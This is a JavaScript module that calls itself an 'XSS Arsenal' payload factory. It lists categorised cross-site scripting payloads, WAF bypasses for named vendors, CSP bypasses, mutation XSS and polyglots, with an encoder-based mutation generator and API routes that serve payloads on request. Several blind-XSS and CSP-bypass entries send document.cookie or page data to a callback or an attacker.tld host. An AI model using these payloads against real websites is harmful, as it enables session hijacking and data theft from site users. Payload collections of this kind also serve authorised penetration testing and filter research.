'use strict';

// ═══════════════════════════════════════════════════════════════════════════
// OMNI XSS Arsenal — Payload Factory pentester-grade
// ═══════════════════════════════════════════════════════════════════════════
// Base de payloads XSS catégorisés + générateur de mutations contextuelles
// (WAF bypass, filter evasion, DOM clobbering, mutation XSS, polyglots).
// Inspiré de PortSwigger Research, PayloadsAllTheThings, HackTricks, BrutLogic.
//
// Chaque payload porte : { id, category, context, payload, waf, csp, notes }
// Catégories : basic, img, svg, iframe, event, style, meta, link, body,
//              input, details, video, audio, object, template, dom,
//              csp-bypass, waf-bypass, polyglot, mutation, filter-bypass,
//              blind, oob, framework (angular, react, vue), unicode
// ═══════════════════════════════════════════════════════════════════════════

const MARKER = 'OMNI_XSS';

// ─── 1. PAYLOADS CORE — par contexte d'injection ──────────────────────────
const CORE_PAYLOADS = [
  // ─── HTML body context (plain reflection)
  { id:'html-script',    category:'basic',     context:'html',   payload:`<script>alert('${MARKER}')</script>`,                            notes:'Classic script tag' },
  { id:'html-img',       category:'img',       context:'html',   payload:`<img src=x onerror=alert('${MARKER}')>`,                        notes:'img onerror, works 99% of time' },
  { id:'html-img-nq',    category:'img',       context:'html',   payload:`<img src=x onerror=alert(/${MARKER}/.source)>`,                 notes:'No quotes in payload' },
  { id:'html-svg',       category:'svg',       context:'html',   payload:`<svg onload=alert('${MARKER}')>`,                               notes:'SVG onload, compact' },
  { id:'html-svg-attr',  category:'svg',       context:'html',   payload:`<svg><script>alert('${MARKER}')</script></svg>`,                notes:'SVG script child' },
  { id:'html-iframe',    category:'iframe',    context:'html',   payload:`<iframe src="javascript:alert('${MARKER}')">`,                  notes:'iframe javascript:' },
  { id:'html-iframe-sd', category:'iframe',    context:'html',   payload:`<iframe srcdoc="<script>alert('${MARKER}')</script>">`,          notes:'iframe srcdoc bypass CSP strict-dynamic' },
  { id:'html-body-on',   category:'body',      context:'html',   payload:`<body onload=alert('${MARKER}')>`,                              notes:'body onload' },
  { id:'html-input',     category:'input',     context:'html',   payload:`<input onfocus=alert('${MARKER}') autofocus>`,                  notes:'input autofocus trigger' },
  { id:'html-video',     category:'video',     context:'html',   payload:`<video><source onerror=alert('${MARKER}')>`,                    notes:'video source onerror' },
  { id:'html-audio',     category:'audio',     context:'html',   payload:`<audio src=x onerror=alert('${MARKER}')>`,                      notes:'audio onerror' },
  { id:'html-details',   category:'details',   context:'html',   payload:`<details open ontoggle=alert('${MARKER}')>`,                    notes:'details ontoggle auto-triggered' },
  { id:'html-marquee',   category:'basic',     context:'html',   payload:`<marquee onstart=alert('${MARKER}')>`,                          notes:'Legacy marquee onstart' },
  { id:'html-meta',      category:'meta',      context:'html',   payload:`<meta http-equiv="refresh" content="0;url=javascript:alert('${MARKER}')">`, notes:'meta refresh JS redirect' },
  { id:'html-link',      category:'link',      context:'html',   payload:`<link rel=import href="data:text/html,<script>alert('${MARKER}')</script>">`, notes:'HTML Imports (legacy)' },
  { id:'html-object',    category:'object',    context:'html',   payload:`<object data="data:text/html,<script>alert('${MARKER}')</script>">`, notes:'object data URI' },
  { id:'html-embed',     category:'object',    context:'html',   payload:`<embed src="data:text/html,<script>alert('${MARKER}')</script>">`,   notes:'embed data URI' },
  { id:'html-form',      category:'basic',     context:'html',   payload:`<form><button formaction="javascript:alert('${MARKER}')">X`,    notes:'formaction, no </form> needed' },
  { id:'html-math',      category:'svg',       context:'html',   payload:`<math><mtext><table><mglyph><style><![CDATA[</style><img src=x onerror=alert('${MARKER}')>]]>`, notes:'Mutation XSS via mathml + mglyph (Firefox classic)' },
  { id:'html-template',  category:'template',  context:'html',   payload:`<template><script>alert('${MARKER}')</script></template>`,      notes:'template child script (DOM parse differs)' },

  // ─── Attribute context (inside ="…")
  { id:'attr-break',     category:'basic',     context:'attr',   payload:`" onmouseover=alert('${MARKER}') x="`,                          notes:'Break attribute quote + onmouseover' },
  { id:'attr-autofocus', category:'input',     context:'attr',   payload:`" autofocus onfocus=alert('${MARKER}') x="`,                    notes:'Break + autofocus trigger' },
  { id:'attr-nospace',   category:'basic',     context:'attr',   payload:`"onmouseenter=alert\`${MARKER}\`//`,                            notes:'No space, template literal, comment' },
  { id:'attr-single-q',  category:'basic',     context:'attr',   payload:`' onmouseover=alert('${MARKER}') x='`,                          notes:'Single-quote break' },
  { id:'attr-nobreak',   category:'basic',     context:'attr',   payload:`x onmouseover=alert('${MARKER}')`,                              notes:'Unquoted attribute — no break needed' },

  // ─── JS context (inside <script>var x="…")
  { id:'js-break',       category:'basic',     context:'js',     payload:`";alert('${MARKER}');//`,                                       notes:'Break JS string' },
  { id:'js-template',    category:'basic',     context:'js',     payload:`\${alert('${MARKER}')}`,                                        notes:'Break template literal' },
  { id:'js-close-tag',   category:'basic',     context:'js',     payload:`</script><svg onload=alert('${MARKER}')>`,                      notes:'Close script, inject' },
  { id:'js-regex',       category:'basic',     context:'js',     payload:`/;alert('${MARKER}');//`,                                       notes:'Break regex literal' },

  // ─── URL context (inside href="…")
  { id:'url-javascript', category:'basic',     context:'url',    payload:`javascript:alert('${MARKER}')`,                                 notes:'javascript: URI' },
  { id:'url-data',       category:'basic',     context:'url',    payload:`data:text/html,<script>alert('${MARKER}')</script>`,            notes:'data: URI' },
  { id:'url-vbscript',   category:'basic',     context:'url',    payload:`vbscript:msgbox('${MARKER}')`,                                  notes:'Legacy IE' },

  // ─── CSS context
  { id:'css-expr',       category:'style',     context:'css',    payload:`expression(alert('${MARKER}'))`,                                notes:'IE expression()' },
  { id:'css-url',        category:'style',     context:'css',    payload:`background:url('javascript:alert(\`${MARKER}\`)')`,             notes:'CSS url() javascript' },
  { id:'css-import',     category:'style',     context:'css',    payload:`@import 'javascript:alert(\`${MARKER}\`)'`,                     notes:'CSS @import' }
];

// ─── 2. DOM-BASED XSS (sinks) ─────────────────────────────────────────────
const DOM_PAYLOADS = [
  { id:'dom-hash',       category:'dom',       context:'url',    payload:`#<img src=x onerror=alert('${MARKER}')>`,                       notes:'Trigger if location.hash passed to innerHTML' },
  { id:'dom-eval',       category:'dom',       context:'url',    payload:`?q=);alert('${MARKER}');//`,                                    notes:'Trigger if param → eval()' },
  { id:'dom-settimeout', category:'dom',       context:'js',     payload:`setTimeout('alert(\\x27${MARKER}\\x27)',0)`,                     notes:'Trigger setTimeout string sink' },
  { id:'dom-innerhtml',  category:'dom',       context:'html',   payload:`<img src=x onerror="alert('${MARKER}')">`,                      notes:'innerHTML sink' },
  { id:'dom-write',      category:'dom',       context:'html',   payload:`<svg/onload=alert('${MARKER}')>`,                               notes:'document.write sink (no space before onload)' },
  { id:'dom-location',   category:'dom',       context:'url',    payload:`javascript:alert('${MARKER}')//`,                               notes:'location.href = param sink' }
];

// ─── 3. FILTER BYPASS (keywords blocked) ──────────────────────────────────
const FILTER_BYPASS = [
  { id:'fb-caps',        category:'filter-bypass', context:'html', payload:`<ScRiPt>alert('${MARKER}')</ScRiPt>`,                          notes:'Mixed case bypass naive filters' },
  { id:'fb-nullbyte',    category:'filter-bypass', context:'html', payload:`<scri\x00pt>alert('${MARKER}')</scri\x00pt>`,                   notes:'Null byte in tag' },
  { id:'fb-noalert',     category:'filter-bypass', context:'html', payload:`<img src=x onerror=window['al'+'ert']('${MARKER}')>`,          notes:'Concat alert, bypass "alert" filter' },
  { id:'fb-constructor', category:'filter-bypass', context:'js',   payload:`[]['constructor']['constructor']('alert(1)')()`,              notes:'Function constructor, no "Function"/"eval"' },
  { id:'fb-notag',       category:'filter-bypass', context:'html', payload:`<a onclick=alert('${MARKER}')>X</a>`,                          notes:'Minimal tag, bypass script-tag blocklist' },
  { id:'fb-bgsound',     category:'filter-bypass', context:'html', payload:`<bgsound src=1 onerror=alert('${MARKER}')>`,                   notes:'Obscure tag — slips most blocklists' },
  { id:'fb-cdata',       category:'filter-bypass', context:'html', payload:`<svg><![CDATA[<script>alert('${MARKER}')</script>]]></svg>`,   notes:'CDATA wrapper' },
  { id:'fb-comment',     category:'filter-bypass', context:'html', payload:`<img src/onerror=alert('${MARKER}')>`,                         notes:'Slash substitution for space' },
  { id:'fb-chars',       category:'filter-bypass', context:'html', payload:`<img src=x onerror=alert\`${MARKER}\`>`,                       notes:'Backticks, no parens' },
  { id:'fb-noparen',     category:'filter-bypass', context:'html', payload:`<svg onload=onerror=alert;throw '${MARKER}'>`,                 notes:'throw as argument, no parens' },
  { id:'fb-unicode',     category:'unicode',       context:'js',   payload:`\\u0061lert('${MARKER}')`,                                     notes:'Unicode escape in JS' },
  { id:'fb-html-entity', category:'filter-bypass', context:'html', payload:`<svg><script>&#97;lert('${MARKER}')</script></svg>`,           notes:'HTML entity decoded inside SVG script' },
  { id:'fb-tab',         category:'filter-bypass', context:'html', payload:`<img\tsrc=x\tonerror=alert('${MARKER}')>`,                    notes:'Tab as separator' },
  { id:'fb-newline',     category:'filter-bypass', context:'html', payload:`<img\nsrc=x\nonerror=alert('${MARKER}')>`,                    notes:'Newline separator' },
  { id:'fb-exec-slash',  category:'filter-bypass', context:'html', payload:`<img src=x onerror=&#97;lert('${MARKER}')>`,                   notes:'Entity inside attribute' }
];

// ─── 4. WAF BYPASS (Cloudflare, AWS, Akamai, F5, ModSecurity) ─────────────
const WAF_BYPASS = [
  { id:'waf-cf-1',       category:'waf-bypass', context:'html',  payload:`<svg/onload=alert(/${MARKER}/.source)>`,                        waf:'cloudflare', notes:'CF classic — no quotes in alert' },
  { id:'waf-cf-2',       category:'waf-bypass', context:'html',  payload:`<x contenteditable onbeforeinput=alert(1)>`,                    waf:'cloudflare', notes:'contenteditable + input event' },
  { id:'waf-cf-3',       category:'waf-bypass', context:'html',  payload:`<style onload=alert(1)></style>`,                               waf:'cloudflare', notes:'<style> onload' },
  { id:'waf-cf-4',       category:'waf-bypass', context:'html',  payload:`<img src/onerror=\`alert\x28\`${MARKER}\`\x29\`>`,              waf:'cloudflare', notes:'Hex encoded parens' },
  { id:'waf-aws-1',      category:'waf-bypass', context:'html',  payload:`<a href="javas&#x09;cript:alert('${MARKER}')">x</a>`,           waf:'aws', notes:'AWS WAF — tab entity breaks "javascript"' },
  { id:'waf-aws-2',      category:'waf-bypass', context:'html',  payload:`<svg><animate onbegin=alert('${MARKER}') attributeName=x>`,     waf:'aws', notes:'SVG animate onbegin' },
  { id:'waf-akamai-1',   category:'waf-bypass', context:'html',  payload:`<iframe src=javascript&colon;alert('${MARKER}')>`,              waf:'akamai', notes:'&colon; entity' },
  { id:'waf-akamai-2',   category:'waf-bypass', context:'html',  payload:`<x/oncopy=alert('${MARKER}') contenteditable>copyme`,           waf:'akamai', notes:'oncopy edge' },
  { id:'waf-f5-1',       category:'waf-bypass', context:'html',  payload:`<a onmouseover="alert&lpar;1&rpar;">test`,                      waf:'f5', notes:'HTML entity parens' },
  { id:'waf-modsec-1',   category:'waf-bypass', context:'html',  payload:`<script/+/src=data:text/javascript,alert('${MARKER}')></script>`, waf:'modsecurity', notes:'ModSec rule 941xxx bypass' },
  { id:'waf-imperva-1',  category:'waf-bypass', context:'html',  payload:`<details ontoggle=alert(1) open>`,                              waf:'imperva', notes:'Imperva — details ontoggle' },
  { id:'waf-generic-1',  category:'waf-bypass', context:'html',  payload:`<script>({}).constructor.constructor('alert(\`${MARKER}\`)')()</script>`, waf:'generic', notes:'Indirect eval via constructor chain' },
  { id:'waf-generic-2',  category:'waf-bypass', context:'html',  payload:`<img src=x onerror="eval(atob('YWxlcnQoMSk='))">`,              waf:'generic', notes:'Base64 eval' },
  { id:'waf-generic-3',  category:'waf-bypass', context:'html',  payload:`<svg><set attributeName=onload value=alert('${MARKER}')>`,      waf:'generic', notes:'SVG set attributeName trick' }
];

// ─── 5. CSP BYPASS ────────────────────────────────────────────────────────
const CSP_BYPASS = [
  { id:'csp-base',       category:'csp-bypass', context:'html',  payload:`<base href=//attacker.tld>`,                                    csp:'any', notes:'Hijack base, relative scripts load from attacker' },
  { id:'csp-jsonp',      category:'csp-bypass', context:'html',  payload:`<script src="//accounts.google.com/o/oauth2/revoke?callback=alert"></script>`, csp:'strict-dynamic', notes:'JSONP callback abuse' },
  { id:'csp-dangling',   category:'csp-bypass', context:'html',  payload:`<link rel=prefetch href="//attacker.tld?x=`,                    csp:'any', notes:'Dangling markup exfil' },
  { id:'csp-angular',    category:'csp-bypass', context:'html',  payload:`<div ng-app ng-csp>{{constructor.constructor('alert(1)')()}}`, csp:'script-src-unsafe-eval-blocked', notes:'AngularJS sandbox bypass' },
  { id:'csp-iframe-sd',  category:'csp-bypass', context:'html',  payload:`<iframe srcdoc="<script src=//attacker.tld></script>">`,        csp:'frame-src-not-restricted', notes:'srcdoc sometimes bypasses parent CSP' },
  { id:'csp-nonce-leak', category:'csp-bypass', context:'html',  payload:`<script id="nonce" src="//attacker.tld?x="+document.querySelector('script[nonce]').nonce></script>`, csp:'nonce', notes:'Nonce leakage via DOM clobbering' }
];

// ─── 6. MUTATION XSS (mXSS) — browser parsing quirks ──────────────────────
const MUTATION_XSS = [
  { id:'mxss-1',         category:'mutation', context:'html',    payload:`<listing>&lt;img src=1 onerror=alert('${MARKER}')&gt;</listing>`, notes:'Decoded by listing re-parse' },
  { id:'mxss-2',         category:'mutation', context:'html',    payload:`<noscript><p title="</noscript><img src=x onerror=alert('${MARKER}')>">`, notes:'noscript parse context quirks' },
  { id:'mxss-3',         category:'mutation', context:'html',    payload:`<svg><p><style><a id="</style><img src=x onerror=alert(1)>">`,  notes:'Foreign content → HTML re-parse' },
  { id:'mxss-4',         category:'mutation', context:'html',    payload:`<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert('${MARKER}')>`, notes:'Classic mXSS (Google Caja bypass 2015)' },
  { id:'mxss-5',         category:'mutation', context:'html',    payload:`<xmp><script>alert('${MARKER}')</script></xmp>`,                notes:'xmp — rare, parsing diff' }
];

// ─── 7. POLYGLOTS — run in multiple contexts ──────────────────────────────
const POLYGLOTS = [
  { id:'polyglot-ob',    category:'polyglot', context:'any',      payload:`jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e`, notes:'Ultimate polyglot (BrutLogic) — JS/HTML/attr contexts' },
  { id:'polyglot-small', category:'polyglot', context:'any',      payload:`'">><marquee><img src=x onerror=confirm(1)></marquee>" ></plaintext\\></|\\><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>`, notes:'Multi-context break' },
  { id:'polyglot-min',   category:'polyglot', context:'any',      payload:`"><svg/onload=alert('${MARKER}')>`,                             notes:'Minimal reliable polyglot' },
  { id:'polyglot-tag',   category:'polyglot', context:'any',      payload:`</title></style></textarea></script><svg onload=alert('${MARKER}')>`, notes:'Close any text-only context' }
];

// ─── 8. BLIND XSS (callback) ──────────────────────────────────────────────
const BLIND_PAYLOADS = [
  { id:'blind-img',      category:'blind', context:'html',        payload:`<img src=x onerror="fetch('{CALLBACK}?c='+btoa(document.cookie))">`, notes:'Exfil cookie to callback' },
  { id:'blind-script',   category:'blind', context:'html',        payload:`<script src="{CALLBACK}/x.js"></script>`,                       notes:'Load remote JS beacon' },
  { id:'blind-fetch',    category:'blind', context:'html',        payload:`<svg/onload="fetch('{CALLBACK}?t='+document.title+'|'+document.URL)">`, notes:'Fire-and-forget beacon' },
  { id:'blind-img-tag',  category:'blind', context:'html',        payload:`<img src="{CALLBACK}?r=\${document.referrer}">`,                notes:'Tag referrer' },
  { id:'blind-complete', category:'blind', context:'html',        payload:`<script>new Image().src='{CALLBACK}?c='+btoa(document.cookie+'|'+document.URL+'|'+navigator.userAgent)</script>`, notes:'Full context grab' }
];

// ─── 9. FRAMEWORK-SPECIFIC XSS ────────────────────────────────────────────
const FRAMEWORK_XSS = [
  // Angular
  { id:'fw-ng-1',        category:'framework', context:'html',    payload:`{{constructor.constructor('alert(1)')()}}`,                     notes:'Angular 1.x sandbox bypass (< 1.6)' },
  { id:'fw-ng-2',        category:'framework', context:'html',    payload:`{{$on.constructor('alert(1)')()}}`,                             notes:'Angular 1.x alt bypass' },
  { id:'fw-ng-3',        category:'framework', context:'html',    payload:`{{[].pop.constructor('alert(1)')()}}`,                          notes:'Angular 1.x pop() constructor' },
  // Vue
  { id:'fw-vue-1',       category:'framework', context:'html',    payload:`<x v-html="'<img src=x onerror=alert(1)>'">`,                   notes:'Vue v-html sink' },
  { id:'fw-vue-2',       category:'framework', context:'html',    payload:`{{_c.constructor('alert(1)')()}}`,                              notes:'Vue 2 mustache constructor' },
  // React (rare — dangerouslySetInnerHTML)
  { id:'fw-react-1',     category:'framework', context:'html',    payload:`<div dangerouslySetInnerHTML={{__html:'<img src=x onerror=alert(1)>'}}/>`, notes:'React sink via dangerouslySetInnerHTML' },
  // Jinja / Server-side template (SSTI gateway to XSS)
  { id:'fw-jinja-1',     category:'framework', context:'html',    payload:`{{7*7}}{{'xss'}}`,                                              notes:'Jinja/Twig detection' },
  // Handlebars
  { id:'fw-hbs-1',       category:'framework', context:'html',    payload:`{{#with "constructor"}}{{#with split as |constructor|}}{{#with "x" as |x|}}{{this.pop}}{{/with}}{{/with}}{{/with}}`, notes:'Handlebars RCE/XSS' }
];

// ─── 10. OOB / OUT-OF-BAND ────────────────────────────────────────────────
const OOB_PAYLOADS = [
  { id:'oob-dns',        category:'oob', context:'html',          payload:`<img src="{OOB}/xss.png">`,                                     notes:'DNS exfil via Burp Collaborator / interactsh' },
  { id:'oob-link',       category:'oob', context:'html',          payload:`<link rel=dns-prefetch href="//{OOB}">`,                        notes:'Prefetch DNS lookup' }
];

// ─── Agrégat global ───────────────────────────────────────────────────────
const ARSENAL = [
  ...CORE_PAYLOADS, ...DOM_PAYLOADS, ...FILTER_BYPASS, ...WAF_BYPASS,
  ...CSP_BYPASS, ...MUTATION_XSS, ...POLYGLOTS, ...BLIND_PAYLOADS,
  ...FRAMEWORK_XSS, ...OOB_PAYLOADS
];

// ─── Encodeurs pour WAF bypass ────────────────────────────────────────────
const ENCODERS = {
  htmlEntities: (s) => s.replace(/./g, c => `&#${c.charCodeAt(0)};`),
  htmlEntitiesHex: (s) => s.replace(/./g, c => `&#x${c.charCodeAt(0).toString(16)};`),
  urlEncode: (s) => encodeURIComponent(s),
  urlEncodeDouble: (s) => encodeURIComponent(encodeURIComponent(s)),
  unicodeEscape: (s) => s.replace(/./g, c => `\\u${c.charCodeAt(0).toString(16).padStart(4,'0')}`),
  base64: (s) => Buffer.from(s).toString('base64'),
  hexEscape: (s) => s.replace(/./g, c => `\\x${c.charCodeAt(0).toString(16).padStart(2,'0')}`),
  case: (s) => s.split('').map((c,i) => i % 2 ? c.toUpperCase() : c.toLowerCase()).join(''),
  spaceToTab: (s) => s.replace(/ /g, '\t'),
  spaceToSlash: (s) => s.replace(/ /g, '/'),
  spaceToComment: (s) => s.replace(/ /g, '/**/')
};

// ─── Générateur de mutations ──────────────────────────────────────────────
function mutate(payload, techniques = ['case','spaceToSlash','htmlEntitiesHex']) {
  const out = [{ payload, tech: 'original' }];
  for (const t of techniques) {
    if (ENCODERS[t]) out.push({ payload: ENCODERS[t](payload), tech: t });
  }
  return out;
}

// ─── Sélection contextuelle intelligente ──────────────────────────────────
function pickForContext(context, { waf, csp, framework, limit = 20 } = {}) {
  let list = ARSENAL.filter(p => p.context === context || p.context === 'any');
  if (waf) list = list.filter(p => !p.waf || p.waf === waf || p.waf === 'generic').concat(
    WAF_BYPASS.filter(p => p.waf === waf || p.waf === 'generic')
  );
  if (csp) list = list.concat(CSP_BYPASS);
  if (framework) list = list.concat(FRAMEWORK_XSS.filter(p => p.id.includes(framework)));
  // Dedup by id, keep priority to context match
  const seen = new Set();
  return list.filter(p => !seen.has(p.id) && seen.add(p.id)).slice(0, limit);
}

// ─── Génération ciblée avec contextualisation de la cible ─────────────────
function generatePayloads(target = {}) {
  const {
    url, param, reflectionContext = 'html',
    callback, oob, waf, csp, framework,
    withMutations = false, limit = 50
  } = target;

  let selected = pickForContext(reflectionContext, { waf, csp, framework, limit });

  // Placeholders replacement
  selected = selected.map(p => ({
    ...p,
    payload: p.payload
      .replace(/\{CALLBACK\}/g, callback || `https://blind.example.com/${MARKER}`)
      .replace(/\{OOB\}/g, oob || `${MARKER}.oob.example.com`)
  }));

  if (withMutations) {
    const expanded = [];
    for (const p of selected) {
      const muts = mutate(p.payload);
      for (const m of muts) expanded.push({ ...p, payload: m.payload, mutation: m.tech });
    }
    return expanded.slice(0, limit * 3);
  }
  return selected;
}

// ─── Score de risque pour une réflexion détectée ──────────────────────────
function scoreReflection({ payload, body, encoded, context }) {
  let score = 0;
  if (!body || !payload) return { score, verdict: 'no-reflection' };
  const raw = body.includes(payload);
  const neutralised = body.includes(payload.replace(/[<>"'&]/g, ''));
  if (raw) score += 60;
  if (encoded) score -= 30;
  if (context === 'html' && raw) score += 20;
  if (context === 'js' && raw) score += 25;
  if (context === 'attr' && raw) score += 15;
  if (neutralised && !raw) score += 10;
  score = Math.max(0, Math.min(100, score));
  const verdict = score >= 70 ? 'likely-xss' : score >= 40 ? 'suspect' : score >= 10 ? 'reflected-neutralised' : 'no-reflection';
  return { score, verdict };
}

// ─── Catégories statistiques ──────────────────────────────────────────────
function stats() {
  const byCategory = {};
  const byContext = {};
  const byWaf = {};
  for (const p of ARSENAL) {
    byCategory[p.category] = (byCategory[p.category] || 0) + 1;
    byContext[p.context] = (byContext[p.context] || 0) + 1;
    if (p.waf) byWaf[p.waf] = (byWaf[p.waf] || 0) + 1;
  }
  return { total: ARSENAL.length, byCategory, byContext, byWaf, encoders: Object.keys(ENCODERS).length };
}

// ─── Routes Fastify ───────────────────────────────────────────────────────
function registerRoutes(app) {
  app.get('/api/xss/arsenal', async () => ({ payloads: ARSENAL, stats: stats() }));
  app.get('/api/xss/stats', async () => stats());
  app.post('/api/xss/generate', async (req) => ({ payloads: generatePayloads(req.body || {}) }));
  app.post('/api/xss/mutate', async (req) => ({
    mutations: mutate((req.body || {}).payload || '', (req.body || {}).techniques)
  }));
  app.post('/api/xss/score', async (req) => scoreReflection(req.body || {}));
  app.get('/api/xss/categories', async () => {
    const cats = {};
    ARSENAL.forEach(p => {
      cats[p.category] = cats[p.category] || { count: 0, samples: [] };
      cats[p.category].count++;
      if (cats[p.category].samples.length < 3) cats[p.category].samples.push(p);
    });
    return { categories: cats };
  });
}

module.exports = {
  ARSENAL, CORE_PAYLOADS, DOM_PAYLOADS, FILTER_BYPASS, WAF_BYPASS,
  CSP_BYPASS, MUTATION_XSS, POLYGLOTS, BLIND_PAYLOADS, FRAMEWORK_XSS,
  OOB_PAYLOADS, ENCODERS,
  mutate, pickForContext, generatePayloads, scoreReflection, stats,
  registerRoutes, MARKER
};
